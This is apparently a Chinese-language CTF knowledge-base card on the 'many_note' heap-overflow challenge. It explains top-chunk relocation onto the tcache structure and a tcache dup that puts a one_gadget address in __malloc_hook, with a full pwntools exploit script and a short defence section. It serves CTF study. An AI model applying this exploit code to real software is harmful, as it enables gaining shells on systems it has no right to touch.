---
id: ctf-pwn-heap-overflow-top-chunk-relocate-tcachebin-malloc-hook-onegadget
title: many_note 堆溢出利用：反复 malloc 使 top chunk 被 free 且 top 指针前移到 tcache 结构前，改大 top size 后 malloc 进 tcache_bin 区写 __malloc_hook → tcache dup → one_gadget
type: scenario
domain: ctf
path: ctf/pwn
technique: top-chunk-relocate-tcache-bin-malloc-hook-tcache-dup-onegadget
tags:
- ctf
- pwn
- heap
- top-chunk
- tcache
- malloc-hook
- tcache-dup
- one-gadget
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1321
  verified_at: '2026-12-16T13:37:33+08:00'
  notes: 已对照原文与 exp 核对：反复 malloc 使 top 被 free 前移、改 top size、malloc 进 tcache_bin 写 __malloc_hook、tcache dup+one_gadget 与原文一致；原文未附 flag 输出，已修正表述；未复测。
url: /docs/ctf/pwn/ctf-pwn-heap-overflow-top-chunk-relocate-tcachebin-malloc-hook-onegadget/
draft: false
kb_aliases:
- many_note 题解
- top chunk 前移 tcache_bin
- tcache_bin 区覆盖 __malloc_hook
- malloc 到 tcache 结构
---

## 一句话结论

一道带**堆溢出**的 note 题（注入点：输入 content 时堆溢出）。作者不走 house of Orange，而是利用 malloc 的 top chunk 行为：当连续 malloc 把 top chunk 耗尽到小于请求大小时，旧 top 被 free 并把 arena 的 top 指针前移（落在 tcache 管理块 tcache_bin 之前）；此时改大伪造 top 的 size 并继续 malloc，就能把 **tcache_bin 区域**当普通 chunk malloc 出来——往其中写入 `__malloc_hook` 地址，再做 tcache dup 把 one_gadget 写到 `__malloc_hook`，最后触发一次 malloc 拿 shell。

## 原理

- **漏洞点**：note 菜单的 `add(size, padding, data)` 在写 content 时存在堆溢出（原文："输入 content 的时候有个堆溢出"）。
- **总体思路（原文）**：“当不断 malloc 的时候，top chunk 大小小于请求大小时，会把 top_chunk free 掉，并且把 arena 里面 top 指针改到前面去，会在 tcache_bin（用来管理 tcache 的一个 chunk，大小 0x250）前面；然后把 topchunk 大小改大，然后不断 malloc，会 malloc 到 tcachebin 区域，这时 malloc 出来，写一个 malloc_hook 的地址到 tcache_bin 里，然后 tcache_dup，写 onegadget 到 malloc_hook 即可”。
- **泄漏**：程序开局把输入的名字回显/管理区，利用 stdout 相关结构/输出泄露 `_IO_2_1_stdout_` 附近地址（exp：`rv(6)` 读到 `io_stdout - libc.symbols['_IO_2_1_stdout_']` 得 libcbase，并打印 `__malloc_hook` 地址）。
- **布置 top**：先 `add(0x2000,1024)` 七次 + `add(0x2000,0x3e8)` + `add(0x5d0,0)` + 再 15 次 `add(0x2000,1024)` + `add(0x2000,0x3d0-1)`；然后用两个小 add 的溢出把相邻 chunk 头写成 `p64(0)+p64(0x30b1)`（伪造/放大 top size），`add(0x1000-0x6a0,0)` 把 top 推到位。
- **打 tcache_bin 结构 → malloc_hook**：用 `p64(0x1010101010101)*2 + p64(__malloc_hook_addr-0x23)*10` 的 0x240 大 payload（多次重复 hook-0x23 作为 tcache 链指针）经溢出写入；随后用 `'a'*3+p64(onegadget)*5`（ljust 0x68）写 one_gadget（可选 libc 偏移 0x40e86 / 0x40eda / 0xdea81 之一）；`menu(0); sla('Size:','104')` 触发 malloc → `__malloc_hook = one_gadget` 执行。

## 触发条件

- 存在 add（可控 size/padding/content 且写入有溢出）、可选 edit/delete 的堆菜单题；glibc 有 tcache（2.26–2.3x，含 tcache_bin 结构）。
- 能泄漏 libc 地址（输出/输出结构）。
- 使用容器内目标 libc（`libc.so.6` 提供符号与 one_gadget 偏移）。

## 利用步骤

1. 跑题抓交互格式（`name:`、`Choice:`、`Size:`、`Padding:`、`(0/1):`、`Content:`），确认 content 写入有溢出。
2. 泄漏 libc：按 exp 读取 stdout 泄露（`io_stdout - libc.symbols['_IO_2_1_stdout_']`），算出 libcbase 与 `__malloc_hook` 地址。
3. 反复 `add(0x2000, 1024)` 把小 top 耗尽触发“free top 并前移 top 指针”，配合 `add(0x2000,0x3e8)`/`add(0x5d0,0)` 等留空位。
4. 用溢出写 `p64(0)+p64(0x30b1)` 放大 top size，继续 `add(0x1000-0x6a0,0)`。
5. 写 0x240 payload（`p64(0x1010101010101)*2` + 10 个 `__malloc_hook-0x23`）把 tcache 链指向 malloc_hook 附近。
6. 写 0x68 payload（`'a'*3 + p64(onegadget)*5`）完成 tcache dup 覆盖 `__malloc_hook`；再 `add(104)` 触发 malloc → one_gadget 拿 shell。
7. 读取 flag（原文给出本地/远端 exp 脚本，未附 flag 输出）。

## PoC

```python
from pwn import *
libc = ELF("./libc.so.6")
# ... connect/本地 ld 启动 ...
sa('name:','a'*0x8)
ru('to Many Notes, '); rv(0x8); leak=u64(rv(6).ljust(8,'\x00'))
libc.address = leak - libc.symbols['_IO_2_1_stdout_']
__malloc_hook_addr = libc.symbols['__malloc_hook']

for i in range(0x7): add(0x2000, 1024)
add(0x2000, 0x3e8); add(0x5d0, 0)
for i in range(0xf): add(0x2000, 1024)
add(0x2000, 0x3d0-1)

payload2 = 'a'*0x10 + p64(0x0) + p64(0x30b1)      # 溢出写相邻 chunk 头/top size
add(0x20, 0, [ 'a'*0x10, payload2 ])
add(0x1000-0x6a0, 0)

payload = p64(0x1010101010101)*2 + p64(__malloc_hook_addr-0x23)*10
payload = payload.ljust(0x240, '\x00')
add(0x240, 0, [payload])

onegadget = 0xdea81 + libc.address                 # 候选 0x40e86 / 0x40eda / 0xdea81
payload = 'a'*3 + p64(onegadget)*5
payload = payload.ljust(0x68, '\x00')
add(0x68, 0, [payload])
menu(0); sla('Size:', '104')                       # 触发 malloc -> __malloc_hook -> one_gadget
p.interactive()
```

说明：PoC 按原文 exp 整理（本地路径/参数已去），原文未在远端以一句话验证 shell，但对本地 libc 给出可复现脚本；本会话未复测。

## 变体与关联

- 原文指出该题还有第二种做法 **house of Orange**（`_IO_list_all` 伪造 FSM 触发），本卡只覆盖其使用的 tcache 路线。
- 关联：[[ctf-pwn-glibc227-tcache-dup-stdout-leak-freehook-system]]、[[ctf-pwn-glibc227-tcache-fill-same-chunk-unsorted-show-leak-freehook]]（tcache dup / unsorted 泄漏套路）、[[ctf-pwn-vm-heap-uaf-largebin-environ-stack-rop]]。
- 变体：把 tcache_bin 当作可分配块后，除 `__malloc_hook` 也可打 `__free_hook` 或 tcache 结构本身的 counts 字段（原文用 `0x1010101010101` 做 count 填充）。

## 检测与防御

- 出题/防护：add 的 content 写入按传入 size 截断（`read(0, buf, size)`），大 shell（0x2000）需谨慎；开启 tcache 校验（glibc ≥2.29 有 tcache key 检查，会拦 tcache dup）。
- 分析：关注 top chunk size 篡改与 tcache counts 被写的迹象；libc 版本 tcache 字段布局随版本变化。
